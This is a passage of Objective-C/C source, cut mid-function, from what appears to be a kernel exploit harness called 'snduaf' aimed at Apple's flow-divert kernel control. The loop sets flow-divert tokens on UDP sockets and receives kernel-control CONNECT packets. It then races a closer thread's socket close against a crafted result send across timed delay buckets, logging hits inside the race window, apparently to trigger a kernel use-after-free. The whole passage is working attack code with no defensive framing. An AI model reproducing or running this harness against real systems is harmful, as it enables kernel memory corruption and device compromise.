            if (kfd < 0) {
                [[ProbeLog shared] log:@"snduaf: kctl reconnect FAIL errno=%d(%s) at round=%llu", ce2, strerror(ce2), rounds];
                break;
            }
            kunit = ku2;
            krounds = 0;
            snd_send_group_init(kfd, "reinit");
        }

        int opt_err = 0, sb_err = 0;
        int u = snd_make_udp(&dst, use_options, 1, &opt_err, &sb_err);
        if (u < 0) { token_fail++; continue; }

        uint8_t tok[32];
        uint32_t tunit = use_unit_token ? kunit : SND_FD_SENTINEL;
        size_t tlen = snd_build_token(tok, tunit);
        errno = 0;
        int tr = setsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tlen);
        int te = errno;
        if (tr != 0 && !use_unit_token) {
            // fallback: token with the assigned in-process unit
            use_unit_token = 1;
            tunit = kunit;
            tlen = snd_build_token(tok, tunit);
            errno = 0;
            tr = setsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tlen);
            te = errno;
        }
        if (tr != 0) {
            token_fail++;
            if (token_fail_logged < 6) {
                token_fail_logged++;
                [[ProbeLog shared] log:@"snduaf: token setsockopt FAIL unit=%#x errno=%d(%s)", tunit, te, strerror(te)];
            }
            close(u);
            continue;
        }

        errno = 0;
        ssize_t sr0 = sendto(u, payload, plen, 0, (struct sockaddr *)&dst, sizeof dst);
        int se0 = errno;
        if (sr0 != (ssize_t)plen) {
            // maybe send buffer too small; try smaller payload once and remember
            if (token_fail_logged < 8) {
                token_fail_logged++;
                [[ProbeLog shared] log:@"snduaf: sendto(%zu) -> %zd errno=%d(%s); fallback plen=4000",
                    plen, sr0, se0, strerror(se0)];
            }
            plen = 4000;
            errno = 0;
            sr0 = sendto(u, payload, plen, 0, (struct sockaddr *)&dst, sizeof dst);
            se0 = errno;
            if (sr0 != (ssize_t)plen) {
                token_fail++;
                close(u);
                continue;
            }
        }
        // second buffered datagram (so the flush loop runs pru_send more than once)
        size_t plen2 = plen;
        (void)sendto(u, payload, plen2, 0, (struct sockaddr *)&dst, sizeof dst);

        uint8_t first[16] = {0};
        int n = -1, type = -1, disc = -1, prc = 0, rerr = 0;
        uint32_t conn_be = 0;
        int got = snd_recv_connect(kfd, &conn_be, 5, first, &n, &type, &disc, &prc, &rerr);
        if (!got) {
            recv_fail++;
            if (recv_fail <= 12 || (recv_fail & 63) == 1) {
                [[ProbeLog shared] log:@"snduaf: recv CONNECT fail n=%d type=%d disc=%d poll=%d rerr=%d round=%llu -> reconnect kctl",
                    n, type, disc, prc, rerr, rounds];
            }
            close(u);
            // Drop the kctl group and start a fresh one: a wedged group->send_queue
            // (CTL_ENQUEUE_BLOCKED) would otherwise silently swallow all CONNECT packets.
            close(kfd);
            uint32_t ku2 = 0; int ce2 = 0;
            kfd = snd_connect_unit(fd_id, SND_FD_SENTINEL, &ku2, &ce2);
            if (kfd < 0) {
                [[ProbeLog shared] log:@"snduaf: kctl reconnect FAIL errno=%d(%s) at round=%llu", ce2, strerror(ce2), rounds];
                break;
            }
            kunit = ku2;
            krounds = 0;
            use_unit_token = 0;
            snd_send_group_init(kfd, "reinit");
            continue;
        }

        static uint8_t rbuf[8192];
        size_t rlen = snd_build_result(rbuf, sizeof rbuf, conn_be, SND_PAD_TLVS, 1);
        if (rlen == 0) { close(u); continue; }

        // delay sweep: 20us .. 260us in 20us buckets (bucket = delay_us/20 -> 1..12)
        int b = (int)(rounds % SND_NBUCKET);
        uint32_t jit = (uint32_t)(rand() % 20000);
        uint64_t delay_ns = (uint64_t)(b * 20000 + jit); /* 0..300us, uniform-ish per bucket */
        int bidx = (int)(delay_ns / 20000); if (bidx >= SND_NBUCKET) bidx = SND_NBUCKET - 1;

        atomic_store_explicit(&g_closer_fd, u, memory_order_relaxed);
        atomic_store_explicit(&g_closer_delay_ns, delay_ns, memory_order_relaxed);
        uint64_t tsig = snd_now_ns();
        atomic_store_explicit(&g_sig_ns, tsig, memory_order_relaxed);
        int myseq = ++seq;
        atomic_store_explicit(&g_closer_req, myseq, memory_order_release);

        uint64_t ts0 = snd_now_ns();
        errno = 0;
        ssize_t kr = send(kfd, rbuf, rlen, 0);
        int ke = errno;
        uint64_t ts1 = snd_now_ns();

        // wait for closer
        uint64_t w0 = snd_now_ns();
        int done;
        for (;;) {
            done = atomic_load_explicit(&g_closer_done, memory_order_acquire);
            if (done == myseq) break;
            if (snd_now_ns() - w0 > 30000000ull) break; /* 30ms */
            snd_pause();
        }
        if (done != myseq) {
            stuck++;
            [[ProbeLog shared] log:@"snduaf: closer STUCK seq=%d round=%llu fd=%d delay=%lluns", myseq, rounds, u, (unsigned long long)delay_ns];
            break;
        }
        uint64_t tc0 = atomic_load_explicit(&g_c0_ns, memory_order_relaxed);
        uint64_t tc1 = atomic_load_explicit(&g_c1_ns, memory_order_relaxed);
        int cerr = atomic_load_explicit(&g_closer_errno, memory_order_relaxed);

        double send_us = (double)(ts1 - ts0) / 1000.0;
        double close_us = (double)(tc1 - tc0) / 1000.0;
        double cstart_rel_us = ((double)tc0 - (double)ts0) / 1000.0;
        double cend_rel_us = ((double)tc1 - (double)ts0) / 1000.0;
        int is_early = (tc1 < ts0);
        int is_late = (tc0 > ts1);
        int is_inside = (tc0 >= ts0 && tc1 <= ts1);

        if (is_early) early++;
        if (is_late) late++;
        if (is_inside) inside++;
        if (kr != (ssize_t)rlen) send_err++;
        if (cerr != 0) {
            close_err++;
            if (close_err <= 6) {
                [[ProbeLog shared] log:@"snduaf: close errno=%d (%s) round=%llu", cerr, strerror(cerr), rounds];
            }
            close(u); /* closer failed to close it */
        }

        struct snd_bstat *st = &bs[bidx];
        st->n++;
        if (is_early) st->early++;
        if (is_late) st->late++;
        if (is_inside) st->inside++;
        if (kr != (ssize_t)rlen) st->send_err++;
        if (cerr != 0) st->close_err++;
        st->cb[snd_cbucket(close_us)]++;
        st->sum_send_us += (uint64_t)send_us;
        st->sum_close_us += (uint64_t)close_us;
        cb_all[snd_cbucket(close_us)]++;

        if (detail_logs < 14 || (is_inside && detail_logs < 40) || close_us > 150.0) {
            if (detail_logs < 40) {
                detail_logs++;
                [[ProbeLog shared] log:@"snduaf: r=%llu delay=%.1fus cstart=%+.1f cend=%+.1f send=%.1fus close=%.1fus%s%s%s",
                    rounds, (double)delay_ns / 1000.0, cstart_rel_us, cend_rel_us,
                    send_us, close_us,
                    is_early ? " EARLY" : "", is_inside ? " INSIDE" : "", is_late ? " LATE" : ""];
            }
        }

        {
            int drained = snd_drain_kfd(kfd);
            if (drained > 0) {
                drain_total += (uint64_t)drained;
                if (drain_total <= 8) {
                    [[ProbeLog shared] log:@"snduaf: drained %d extra kctl packets after round %llu (total=%llu)",
                        drained, rounds, drain_total];
                }
            }
        }

        rounds++;
        krounds++;

        double tn = snd_now_s();
        if (tn - t_last_log >= 1.0) {
            t_last_log = tn;
            [[ProbeLog shared] log:@"snduaf: t=%.0fs rounds=%llu tfail=%llu rfail=%llu serr=%llu cerr=%llu early=%llu inside=%llu late=%llu drain=%llu kctl_unit=%u | close_us <10:%llu 10-30:%llu 30-100:%llu 100-300:%llu >=300:%llu",
                tn - t_start, rounds, token_fail, recv_fail, send_err, close_err,
                early, inside, late, drain_total, kunit,
                cb_all[0], cb_all[1], cb_all[2], cb_all[3], cb_all[4]];
        }
    }

    atomic_store(&g_closer_stop, 1);
    // wake closer if it is spinning on req
    atomic_fetch_add(&g_closer_req, 1);
    pthread_join(cth, NULL);

    [[ProbeLog shared] log:@"snduaf: done rounds=%llu tfail=%llu rfail=%llu serr=%llu cerr=%llu early=%llu inside=%llu late=%llu stuck=%llu drain=%llu",
        rounds, token_fail, recv_fail, send_err, close_err, early, inside, late, stuck, drain_total];
    for (int i = 0; i < SND_NBUCKET; i++) {
        struct snd_bstat *st = &bs[i];
        if (!st->n) continue;
        [[ProbeLog shared] log:@"snduaf: bucket %d delay~%d-%dus n=%llu early=%llu inside=%llu late=%llu serr=%llu cerr=%llu close_us <10:%llu 10-30:%llu 30-100:%llu 100-300:%llu >=300:%llu avg_send=%.1f avg_close=%.1f",
            i, i * 20, (i + 1) * 20, st->n, st->early, st->inside, st->late, st->send_err, st->close_err,
            st->cb[0], st->cb[1], st->cb[2], st->cb[3], st->cb[4],
            st->n ? (double)st->sum_send_us / (double)st->n : 0.0,
            st->n ? (double)st->sum_close_us / (double)st->n : 0.0];
    }

    snd_write_last(@"snduaf: done");
    close(kfd);
    [[ProbeLog shared] log:@"snduaf: end"];
}
